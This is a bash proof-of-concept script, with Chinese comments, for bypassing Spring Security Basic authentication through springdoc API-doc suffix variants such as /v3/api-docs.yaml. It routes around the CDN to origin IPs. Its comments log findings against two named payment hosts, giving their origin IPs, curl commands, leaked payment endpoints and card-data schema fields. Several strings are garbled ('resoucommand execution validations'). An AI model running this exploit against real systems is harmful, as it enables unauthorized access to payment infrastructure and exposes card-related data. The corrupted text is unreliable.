#!/bin/bash
# springdoc 文档后缀变体绕 Spring Security Basic 匹配器 —— 最小复现
# 用法: ./springdoc_yaml_suffix_bypass.sh <HOST> <ORIGIN_IP>
# 注意: 有系统代理时必须 --noproxy '*'，否则 --resolve 无效，请求会走 CDN 得到 403

HOST="${1:?need HOST}"
IP="${2:?need ORIGIN_IP}"
A=(-sk --noproxy '*' --resolve "$HOST:443:$IP")

echo "== 1) 基线：无后缀应被 Basic 挡住 =="
curl "${A[@]}" -D - -o /dev/null "https://$HOST/v3/api-docs" | sed -n '1,6p'

echo "== 2) 后缀变体遍历 =="
for s in .yaml .yml .json ""; do
  curl "${A[@]}" -o "spec$s" -w "/v3/api-docs$s => %{http_code} %{size_download}\n" \
    "https://$HOST/v3/api-docs$s"
done

echo "== 3) 软 200 排除：随机不存在路径 =="
curl "${A[@]}" -o /dev/null -w "/v3/api-docs-zzz-noexist-$$ => %{http_code} %{size_download}\n" \
  "https://$HOST/v3/api-docs-zzz-noexist-$$"

echo "== 4) 对照：UI/资源面与受保护业务面应仍 401 =="
for p in /swagger-ui/index.html /swagger-resoucommand execution validations /v2/api-docs /v3/api-docs/swagger-config /hdapp/00000000-0000-0000-0000-000000000000; do
  curl "${A[@]}" -o /dev/null -w "$p => %{http_code}\n" "https://$HOST$p"
done

echo "== 5) 契约非虚构：只读端点匿名实测 =="
for p in /health-check/health-check /actuator/health; do
  curl "${A[@]}" -o /dev/null -w "$p => %{http_code} %{size_download}\n" "https://$HOST$p"
done

echo "== 6) CDN 复测：去掉 --noproxy/--resolve，判断是否公网可读 =="
curl -sk -o cf_spec.yaml -w "CF /v3/api-docs.yaml => %{http_code} %{size_download}\n" \
  "https://$HOST/v3/api-docs.yaml"
curl -sk -o /dev/null -w "CF /v3/api-docs => %{http_code} %{size_download}\n" \
  "https://$HOST/v3/api-docs"

echo "== 7) 命中后统计接口地图 =="
if [ -s spec.yaml ]; then
  head -3 spec.yaml
  echo "paths 条数: $(grep -c '^  /' spec.yaml)"
  grep -oE '^  /[^:]+' spec.yaml | head -50
  grep -nE 'cardNumber|cvv|maskedPan|tokenValue|cardholderName|cardlastfourdigits|cardSHA2|securitySchemes' spec.yaml | head -20
fi

echo "== 8) 结论提示 =="
echo "无后缀 401 + .yaml 200 且体积 >10KB 且随机路径 404 → 后缀变体绕过成立（matcher 漏配）"
echo "CDN 侧同路径 200 → 升级为公网可读；CDN 侧 403 → 仅源站直连可达（影响面收窄但仍成立）"
echo "全部 401 → 匹配器覆盖完整或 springdoc 已关闭，无洞"

# ---------------------------------------------------------------------------
# 实例 B：payment.germaniasport.hr（源站 91.213.84.21，2026-11-12 task#40 finding_id=316）
# 直连与 Cloudflare 双路 200，公网可直接读取支付契约：
#   curl -sk --noproxy '*' --resolve payment.germaniasport.hr:443:91.213.84.21 \
#        https://payment.germaniasport.hr/v3/api-docs        -> 401 128B Basic realm="Realm"
#   curl -sk --noproxy '*' --resolve payment.germaniasport.hr:443:91.213.84.21 \
#        https://payment.germaniasport.hr/v3/api-docs.yaml   -> 200 87422B
#        Content-Type: application/vnd.oai.openapi，openapi: 3.0.1
#        info.title: "Payment Broker REST - API"
#        35 path / 36 path-method / 54 schemas
#   curl -sk https://payment.germaniasport.hr/v3/api-docs.yaml  -> 200 87422B（经 CF，同内容）
#   curl -sk https://payment.germaniasport.hr/v3/api-docs       -> 401（经 CF 仍被挡）
# 其余变体直连：.json 404 NoResoucommand execution validationFoundException(234B)、/v3/api-docs/swagger-config 401(143B)、
#   /v3/api-docs/swagger-config.yaml 401(148B)、/v2/api-docs 401(128B)、/swagger-ui/index.html 401(138B)、
#   /swagger-resoucommand execution validations 401(134B)、随机路径 404(248B application/json)
# 敏感 schema：
#   CorvusStatusResponseTO -> cardholderName / Surname / Address / City / ZipCode / Email / Phone / cardDetails
#   NotificationRequestTO  -> cardlastfourdigits / cardSHA2 / expdate
#   CorvusFrameSavedCardResponse -> maskedPan / tokenValue
# ---------------------------------------------------------------------------
# 实例 C：payment.mozzartbet.ba（源站 37.77.169.18，与实例 A 同 IP 不同 vhost，2026-11-12 task#40 finding_id=327）
# 独立旧分支实例，spec 体量与实例 A 明显不同（20 paths / 59 schemas / 46162B）：
#   curl -sk --noproxy '*' --resolve payment.mozzartbet.ba:443:37.77.169.18 \
#        https://payment.mozzartbet.ba/zzq9f3a2c-nonexist-8200   -> 404 248B
#        {"exception":"org.springframework.web.servlet.resoucommand execution validation.NoResoucommand execution validationFoundException","path":"/zzq9f3a2c-nonexist-8200"}
#   curl -sk --noproxy '*' --resolve payment.mozzartbet.ba:443:37.77.169.18 \
#        -D - https://payment.mozzartbet.ba/v3/api-docs             -> 401 128B {"status":401,"error":"Unauthorized"}
#                                                                    + WWW-Authenticate: Basic realm="Realm"
#   curl -sk --noproxy '*' --resolve payment.mozzartbet.ba:443:37.77.169.18 \
#        https://payment.mozzartbet.ba/v3/api-docs.yaml             -> 200 46162B
#        Content-Type: application/vnd.oai.openapi，openapi: 3.0.1，title "Payment Broker REST - API"
#        20 path / 59 schemas
#   curl -sk --noproxy '*' --resolve payment.mozzartbet.ba:443:37.77.169.18 \
#        https://payment.mozzartbet.ba/hdapp/00000000-0000-0000-0000-000000000000 -> 401 159B Basic realm="Realm"
# 泄露的 20 条路径（资金面处理器）：
#   /ipg/notification-request（NotificationRequestTO）
#   /hdapp（HdAppResponse：cardNumber / transactionDetails / amount）、/hdapp/{uuid}
#   /aircash/payin/CreateAndConfirmPayment、/aircash/payout、/aircash/payout/approve
#   /depozitron、/depozitron/payout、/depozitron/payin-transfer
#   /mobile-agent/deposit、/mobile-agent/withdrawal
#   /config/webhook
# .ba 经 Cloudflare 访问 .yaml 被 CF 403 → 该实例仅源站直连可读（与实例 A 相同处置）。
# ---------------------------------------------------------------------------